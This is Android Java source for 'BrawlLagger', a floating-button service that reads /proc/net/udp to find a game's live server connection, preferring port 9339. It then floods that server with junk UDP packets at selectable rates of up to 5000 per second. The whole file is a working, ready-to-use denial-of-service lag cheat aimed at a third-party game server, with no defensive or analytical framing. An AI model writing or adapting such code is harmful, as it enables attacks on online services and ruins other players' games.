package com.venice.lagger;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.graphics.Color;
import android.graphics.PixelFormat;
import android.graphics.drawable.GradientDrawable;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.WindowManager;
import android.widget.TextView;

import java.io.BufferedReader;
import java.io.FileReader;
import java.net.DatagramPacket;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.util.Arrays;
import java.util.HashSet;
import java.util.Set;

public class OverlayService extends Service {
    private final Handler main = new Handler(Looper.getMainLooper());
    private WindowManager wm;
    private TextView fab;
    private WindowManager.LayoutParams lp;
    private volatile boolean running = false;
    private String ip;
    private int port;
    private int level = 0;
    private static final String[] NAMES = {"SOFT", "MED", "HARD"};
    private static final int[] PPS = {1000, 2500, 5000};
    private static final int ON_MS = 250;
    private static final int OFF_MS = 750;
    private static final Set<Integer> SKIP =
            new HashSet<>(Arrays.asList(53, 80, 443, 123, 1900, 5353, 67, 68, 546, 547));

    @Override public IBinder onBind(Intent i) { return null; }

    @Override public int onStartCommand(Intent i, int f, int s) {
        NotificationManager nm = getSystemService(NotificationManager.class);
        nm.createNotificationChannel(new NotificationChannel("lag", "Lagger", NotificationManager.IMPORTANCE_LOW));
        Notification n = new Notification.Builder(this, "lag")
                .setContentTitle("BrawlLagger")
                .setContentText("Pulsante flottante attivo")
                .setSmallIcon(android.R.drawable.sym_def_app_icon)
                .build();
        startForeground(1, n);
        show();
        return START_STICKY;
    }

    private void show() {
        wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        fab = new TextView(this);
        fab.setTextColor(Color.WHITE);
        fab.setTextSize(15f);
        fab.setGravity(Gravity.CENTER);
        paint("#8E24AA");
        label("LAG");

        lp = new WindowManager.LayoutParams(190, 190,
                WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE, PixelFormat.TRANSLUCENT);
        lp.gravity = Gravity.TOP | Gravity.START;
        lp.x = 30;
        lp.y = 350;

        fab.setOnTouchListener(new View.OnTouchListener() {
            float dx, dy; int sx, sy; long t0; boolean moved;
            @Override public boolean onTouch(View v, MotionEvent e) {
                switch (e.getActionMasked()) {
                    case MotionEvent.ACTION_DOWN:
                        dx = lp.x - e.getRawX(); dy = lp.y - e.getRawY();
                        sx = lp.x; sy = lp.y; t0 = System.currentTimeMillis(); moved = false;
                        return true;
                    case MotionEvent.ACTION_MOVE:
                        lp.x = (int) (e.getRawX() + dx);
                        lp.y = (int) (e.getRawY() + dy);
                        if (Math.abs(lp.x - sx) > 20 || Math.abs(lp.y - sy) > 20) moved = true;
                        wm.updateViewLayout(fab, lp);
                        return true;
                    case MotionEvent.ACTION_UP:
                        if (!moved) {
                            if (System.currentTimeMillis() - t0 >= 600) cycle();
                            else toggle();
                        }
                        return true;
                }
                return false;
            }
        });
        wm.addView(fab, lp);
    }

    private void label(final String t) { main.post(() -> fab.setText(t)); }

    private void paint(final String color) {
        main.post(() -> {
            GradientDrawable bg = new GradientDrawable();
            bg.setColor(Color.parseColor(color));
            bg.setCornerRadius(95f);
            bg.setStroke(6, Color.WHITE);
            fab.setBackground(bg);
        });
    }

    private void cycle() {
        level = (level + 1) % NAMES.length;
        label(running ? NAMES[level] : "LAG\n" + NAMES[level]);
    }

    private void toggle() {
        if (running) { stop("LAG\n" + NAMES[level]); return; }
        if (!find()) { label("NO\nSRV"); return; }
        running = true;
        paint("#C62828");
        label(NAMES[level]);
        new Thread(this::flood).start();
        new Thread(this::watch).start();
    }

    private void stop(String t) {
        running = false;
        paint("#8E24AA");
        label(t);
    }

    private void watch() {
        while (running) {
            try { Thread.sleep(1000); } catch (InterruptedException e) { return; }
            if (running && !find()) stop("FINE");
        }
    }

    private void flood() {
        try {
            InetAddress addr = InetAddress.getByName(ip);
            byte[] p = new byte[1200];
            DatagramSocket ds = new DatagramSocket();
            while (running) {
                int n = Math.max(20, PPS[level] * ON_MS / 1000);
                long per = (long) (ON_MS * 1_000_000L / n);
                for (int i = 0; i < n && running; i++) {
                    ds.send(new DatagramPacket(p, p.length, addr, port));
                    long t = System.nanoTime() + per;
                    while (System.nanoTime() < t) { }
                }
                Thread.sleep(OFF_MS);
            }
            ds.close();
        } catch (Exception e) {
            running = false;
            paint("#8E24AA");
        }
    }

    private static String v4(String h) {
        return Integer.parseInt(h.substring(6, 8), 16) + "."
                + Integer.parseInt(h.substring(4, 6), 16) + "."
                + Integer.parseInt(h.substring(2, 4), 16) + "."
                + Integer.parseInt(h.substring(0, 2), 16);
    }

    private static String v6(String h) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < 32; i += 4) {
            if (sb.length() > 0) sb.append(':');
            sb.append(h, i, i + 4);
        }
        return sb.toString();
    }

    private boolean find() {
        ip = null;
        String candIp = null;
        int candPort = 0;
        for (String f : new String[]{"/proc/net/udp", "/proc/net/udp6"}) {
            try (BufferedReader r = new BufferedReader(new FileReader(f))) {
                r.readLine();
                String line;
                while ((line = r.readLine()) != null) {
                    String[] c = line.trim().split("\\s+");
                    if (c.length < 3) continue;
                    String[] rem = c[2].split(":");
                    if (rem.length != 2) continue;
                    int pt = Integer.parseInt(rem[1], 16);
                    if (pt == 0 || SKIP.contains(pt)) continue;
                    String a = rem[0];
                    if (a.length() == 8) {
                        String s = v4(a);
                        if (s.startsWith("127.")) continue;
                        if (pt == 9339) { ip = s; port = pt; return true; }
                        if (candIp == null) { candIp = s; candPort = pt; }
                    } else if (a.length() == 32) {
                        if (a.startsWith("0000000000000000FFFF0000")) {
                            String s = v4(a.substring(24, 32));
                            if (pt == 9339) { ip = s; port = pt; return true; }
                            if (candIp == null) { candIp = s; candPort = pt; }
                        } else {
                            String s = v6(a);
                            if (pt == 9339) { ip = s; port = pt; return true; }
                            if (candIp == null) { candIp = s; candPort = pt; }
                        }
                    }
                }
            } catch (Exception e) { }
        }
        if (candIp != null) { ip = candIp; port = candPort; return true; }
        return false;
    }

    @Override public void onDestroy() {
        running = false;
        if (wm != null && fab != null) wm.removeView(fab);
        super.onDestroy();
    }
}
